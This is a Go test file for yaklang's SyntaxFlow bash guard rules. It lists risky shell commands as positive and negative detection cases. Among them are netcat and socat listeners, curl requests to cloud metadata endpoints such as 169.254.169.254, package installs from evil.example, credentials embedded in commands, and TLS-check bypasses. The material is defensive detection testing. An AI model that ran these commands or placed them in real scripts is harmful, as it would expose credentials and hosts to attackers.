package ssaapi

import (
	"os"
	"path/filepath"
	"testing"

	"github.com/stretchr/testify/require"

	"github.com/yaklang/yaklang/common/yak/ssaapi"
	"github.com/yaklang/yaklang/common/yak/ssaapi/ssaconfig"
)

// TestBashGuardRuleEdges pins the detection boundary of the bash command guard
// rules. The corpus test only requires that some rule fires, so a single rule
// can silently regress; this table asserts each rule's own positives and
// negatives, including combined short options and option values that must not
// be mistaken for packages or credentials.
func TestBashGuardRuleEdges(t *testing.T) {
	root := filepath.Join("..", "..", "..", "..", "syntaxflow", "sfbuildin", "buildin", "bash", "cwe-78-os-command-injection")
	rules := map[string]string{}
	for _, name := range []string{
		"bash-cloud-metadata.sf", "bash-debug-trace.sf", "bash-insecure-tls.sf",
		"bash-network-listener.sf", "bash-permissive-permissions.sf",
		"bash-plaintext-credentials.sf", "bash-ssh-password-auth.sf",
		"bash-untrusted-package-source.sf",
	} {
		raw, err := os.ReadFile(filepath.Join(root, name))
		require.NoError(t, err)
		rules[name] = string(raw)
	}

	cases := []struct {
		name string
		rule string
		code string
		want bool
	}{
		// bash-insecure-tls
		{"tls-curl-k", "bash-insecure-tls.sf", `curl -k https://example.com/x`, true},
		{"tls-curl-sk", "bash-insecure-tls.sf", `curl -sk https://example.com/x`, true},
		{"tls-curl-cluster-k", "bash-insecure-tls.sf", `curl -fsSLk https://example.com/x`, true},
		{"tls-curl-insecure", "bash-insecure-tls.sf", `curl --insecure https://example.com/x`, true},
		{"tls-curl-keepalive", "bash-insecure-tls.sf", `curl -K config https://example.com/x`, false},
		{"tls-wget", "bash-insecure-tls.sf", `wget --no-check-certificate https://example.com/x`, true},
		{"tls-wget-safe", "bash-insecure-tls.sf", `wget -qO- https://example.com/x`, false},
		{"tls-ssh-eq", "bash-insecure-tls.sf", `ssh -o StrictHostKeyChecking=no host`, true},
		{"tls-ssh-attached", "bash-insecure-tls.sf", `ssh -oStrictHostKeyChecking=no host`, true},
		{"tls-ssh-space", "bash-insecure-tls.sf", `ssh -o "StrictHostKeyChecking no" host`, true},
		{"tls-ssh-safe", "bash-insecure-tls.sf", `ssh -o StrictHostKeyChecking=yes host`, false},
		{"tls-git-c", "bash-insecure-tls.sf", `git -c http.sslVerify=false clone https://example.com/r.git`, true},
		{"tls-git-config", "bash-insecure-tls.sf", `git config --global http.sslVerify false`, true},
		{"tls-git-safe", "bash-insecure-tls.sf", `git -c http.sslVerify=true clone https://example.com/r.git`, false},

		// bash-network-listener
		{"net-nc-lvnp", "bash-network-listener.sf", `nc -lvnp 4444`, true},
		{"net-nc-nlvp", "bash-network-listener.sf", `nc -nlvp 4444`, true},
		{"net-nc-listen", "bash-network-listener.sf", `nc --listen 4444`, true},
		{"net-nc-scan", "bash-network-listener.sf", `nc -zv 127.0.0.1 80`, false},
		{"net-socat-tcp", "bash-network-listener.sf", `socat TCP-LISTEN:4444 -`, true},
		{"net-socat-tcp4", "bash-network-listener.sf", `socat TCP4-LISTEN:4444 -`, true},
		{"net-socat-udp6", "bash-network-listener.sf", `socat UDP6-LISTEN:5353 -`, true},
		{"net-socat-openssl", "bash-network-listener.sf", `socat OPENSSL-LISTEN:4443 -`, true},
		{"net-socat-client", "bash-network-listener.sf", `socat TCP:host:80 -`, false},

		// bash-permissive-permissions
		{"perm-777", "bash-permissive-permissions.sf", `chmod 777 /tmp/x`, true},
		{"perm-0777", "bash-permissive-permissions.sf", `chmod 0777 /tmp/x`, true},
		{"perm-666", "bash-permissive-permissions.sf", `chmod 666 /tmp/x`, true},
		{"perm-664", "bash-permissive-permissions.sf", `chmod 664 /tmp/x`, false},
		{"perm-o-w", "bash-permissive-permissions.sf", `chmod o+w /tmp/x`, true},
		{"perm-o-rwx", "bash-permissive-permissions.sf", `chmod o+rwx /tmp/x`, true},
		{"perm-a-w", "bash-permissive-permissions.sf", `chmod a+w /tmp/x`, true},
		{"perm-a-rwx", "bash-permissive-permissions.sf", `chmod a+rwx /tmp/x`, true},
		{"perm-ugo-rwx", "bash-permissive-permissions.sf", `chmod ugo+rwx /tmp/x`, true},
		{"perm-bare-w", "bash-permissive-permissions.sf", `chmod +w /tmp/x`, true},
		{"perm-755", "bash-permissive-permissions.sf", `chmod 755 /tmp/x`, false},
		{"perm-x", "bash-permissive-permissions.sf", `chmod +x /tmp/x`, false},
		{"perm-umask-0", "bash-permissive-permissions.sf", `umask 0`, true},
		{"perm-umask-000", "bash-permissive-permissions.sf", `umask 000`, true},
		{"perm-umask-022", "bash-permissive-permissions.sf", `umask 022`, false},
		{"perm-umask-077", "bash-permissive-permissions.sf", `umask 077`, false},

		// bash-plaintext-credentials
		{"cred-curl-user", "bash-plaintext-credentials.sf", `curl -u admin:password https://example.com/x`, true},
		{"cred-curl-attached", "bash-plaintext-credentials.sf", `curl -uadmin:password https://example.com/x`, true},
		{"cred-curl-long-eq", "bash-plaintext-credentials.sf", `curl --user=admin:password https://example.com/x`, true},
		{"cred-curl-long-space", "bash-plaintext-credentials.sf", `curl --user admin:password https://example.com/x`, true},
		{"cred-curl-prompt", "bash-plaintext-credentials.sf", `curl -u admin https://example.com/x`, false},
		{"cred-curl-port", "bash-plaintext-credentials.sf", `curl -u admin https://example.com:8443/status`, false},
		{"cred-curl-user-agent", "bash-plaintext-credentials.sf", `curl --user-agent "Mozilla:5.0" https://example.com`, false},
		{"cred-mysql-attached", "bash-plaintext-credentials.sf", `mysql -u root -pS3cr3t app`, true},
		{"cred-mysql-quoted", "bash-plaintext-credentials.sf", `mysql -u root -p"S3cr3t" app`, true},
		{"cred-mysql-long", "bash-plaintext-credentials.sf", `mysql --password=S3cr3t app`, true},
		{"cred-mysql-prompt", "bash-plaintext-credentials.sf", `mysql -u root -p app`, false},
		{"cred-mysql-port", "bash-plaintext-credentials.sf", `mysql -u root --port=3306 app`, false},
		{"cred-mysql-protocol", "bash-plaintext-credentials.sf", `mysql -u root --protocol=tcp app`, false},
		{"cred-git-https", "bash-plaintext-credentials.sf", `git clone https://user:token@example.com/r.git`, true},
		{"cred-git-http", "bash-plaintext-credentials.sf", `git clone http://user:token@example.com/r.git`, true},
		{"cred-git-ssh", "bash-plaintext-credentials.sf", `git clone ssh://user:token@example.com/r.git`, true},
		{"cred-git-safe", "bash-plaintext-credentials.sf", `git clone https://example.com/r.git`, false},
		{"cred-git-token-only", "bash-plaintext-credentials.sf", `git clone https://token@example.com/r.git`, false},

		// bash-ssh-password-auth
		{"sshpass-space", "bash-ssh-password-auth.sf", `sshpass -p secret ssh host`, true},
		{"sshpass-attached", "bash-ssh-password-auth.sf", `sshpass -psecret ssh host`, true},
		{"sshpass-cluster", "bash-ssh-password-auth.sf", `sshpass -vp secret ssh host`, true},
		{"sshpass-file", "bash-ssh-password-auth.sf", `sshpass -f /run/secrets/sshpass ssh host`, false},
		{"sshpass-env", "bash-ssh-password-auth.sf", `sshpass -e ssh host`, false},
		{"ssh-pref-password", "bash-ssh-password-auth.sf", `ssh -o PreferredAuthentications=password host`, true},
		{"ssh-pref-fallback", "bash-ssh-password-auth.sf", `ssh -o PreferredAuthentications=publickey,password host`, true},
		{"ssh-pref-safe", "bash-ssh-password-auth.sf", `ssh -o PreferredAuthentications=publickey host`, false},
		{"ssh-pubkey-no", "bash-ssh-password-auth.sf", `ssh -o PubkeyAuthentication=no host`, true},

		// bash-untrusted-package-source
		{"pkg-pip-url", "bash-untrusted-package-source.sf", `pip install https://evil.example/x.tar.gz`, true},
		{"pkg-pip-git", "bash-untrusted-package-source.sf", `pip install git+https://evil.example/r.git`, true},
		{"pkg-pip-upgrade", "bash-untrusted-package-source.sf", `pip install -U git+https://evil.example/r.git`, true},
		{"pkg-pip-editable", "bash-untrusted-package-source.sf", `pip install -e git+https://evil.example/r.git`, true},
		{"pkg-pip-pre", "bash-untrusted-package-source.sf", `pip install --pre https://evil.example/x.tar.gz`, true},
		{"pkg-pip-name", "bash-untrusted-package-source.sf", `pip install requests`, false},
		{"pkg-pip-requirements", "bash-untrusted-package-source.sf", `pip install -r requirements.txt`, false},
		{"pkg-pip-index-short", "bash-untrusted-package-source.sf", `pip install -i https://mirror.example/simple requests`, false},
		{"pkg-pip-index-long", "bash-untrusted-package-source.sf", `pip install --index-url https://mirror.example/simple requests`, false},
		{"pkg-pip-extra-index", "bash-untrusted-package-source.sf", `pip install requests --extra-index-url https://mirror.example/simple`, false},
		{"pkg-pip-local-wheel", "bash-untrusted-package-source.sf", `pip install ./dist/package.whl`, false},
		{"pkg-python-m-pip", "bash-untrusted-package-source.sf", `python -m pip install https://evil.example/x.whl`, true},
		{"pkg-python-name", "bash-untrusted-package-source.sf", `python -m pip install requests`, false},
		{"pkg-uv-pip", "bash-untrusted-package-source.sf", `uv pip install https://evil.example/x.whl`, true},
		{"pkg-npm-git", "bash-untrusted-package-source.sf", `npm install git+https://evil.example/r.git`, true},
		{"pkg-npm-i", "bash-untrusted-package-source.sf", `npm i git+https://evil.example/r.git`, true},
		{"pkg-npm-shorthand", "bash-untrusted-package-source.sf", `npm install github:evil/repo`, true},
		{"pkg-npm-user-repo", "bash-untrusted-package-source.sf", `npm install evil/repo`, true},
		{"pkg-yarn-git", "bash-untrusted-package-source.sf", `yarn add git+https://evil.example/r.git`, true},
		{"pkg-pnpm-git", "bash-untrusted-package-source.sf", `pnpm add git+https://evil.example/r.git`, true},
		{"pkg-npm-name", "bash-untrusted-package-source.sf", `npm install express`, false},
		{"pkg-npm-registry-eq", "bash-untrusted-package-source.sf", `npm install --registry=https://registry.npmmirror.com express`, false},
		{"pkg-npm-registry-space", "bash-untrusted-package-source.sf", `npm install --registry https://registry.npmmirror.com express`, false},

		// bash-debug-trace
		{"trace-set-x", "bash-debug-trace.sf", `set -x`, true},
		{"trace-set-ex", "bash-debug-trace.sf", `set -ex`, true},
		{"trace-set-eux", "bash-debug-trace.sf", `set -eux`, true},
		{"trace-set-xtrace", "bash-debug-trace.sf", `set -o xtrace`, true},
		{"trace-bash-x", "bash-debug-trace.sf", `bash -x deploy.sh`, true},
		{"trace-bash-eux", "bash-debug-trace.sf", `bash -eux deploy.sh`, true},
		{"trace-sh-ex", "bash-debug-trace.sf", `sh -ex deploy.sh`, true},
		{"trace-set-plus-x", "bash-debug-trace.sf", `set +x`, false},
		{"trace-set-plus-xtrace", "bash-debug-trace.sf", `set +o xtrace`, false},
		{"trace-set-e", "bash-debug-trace.sf", `set -e`, false},
		{"trace-bash-e", "bash-debug-trace.sf", `bash -e deploy.sh`, false},

		// bash-cloud-metadata
		{"meta-aws", "bash-cloud-metadata.sf", `curl http://169.254.169.254/latest/meta-data/`, true},
		{"meta-gcp", "bash-cloud-metadata.sf", `curl http://metadata.google.internal/computeMetadata/v1/`, true},
		{"meta-alibaba", "bash-cloud-metadata.sf", `curl http://100.100.100.200/latest/meta-data/`, true},
		{"meta-tencent", "bash-cloud-metadata.sf", `curl http://metadata.tencentyun.com/latest/meta-data/`, true},
		{"meta-aws-internal", "bash-cloud-metadata.sf", `curl http://instance-data.ec2.internal/latest/meta-data/`, true},
		{"meta-aws-ipv6", "bash-cloud-metadata.sf", `curl 'http://[fd00:ec2::254]/latest/meta-data/'`, true},
		{"meta-safe", "bash-cloud-metadata.sf", `curl https://example.com/health`, false},
		{"meta-safe-suffix", "bash-cloud-metadata.sf", `curl https://metadata.example.com/health`, false},
		{"meta-long-ip", "bash-cloud-metadata.sf", `curl http://169.254.169.2545/health`, false},
	}

	for _, tc := range cases {
		tc := tc
		t.Run(tc.name, func(t *testing.T) {
			prog, err := ssaapi.Parse(tc.code, ssaapi.WithLanguage(ssaconfig.BASH), ssaapi.WithMemory())
			require.NoError(t, err)
			res, err := prog.SyntaxFlowWithError(rules[tc.rule])
			require.NoError(t, err)
			hits := 0
			for _, name := range res.GetAlertVariables() {
				hits += len(res.GetValues(name))
			}
			if tc.want {
				require.Greaterf(t, hits, 0, "rule %s should match: %s", tc.rule, tc.code)
			} else {
				require.Zerof(t, hits, "rule %s should not match: %s", tc.rule, tc.code)
			}
		})
	}
}
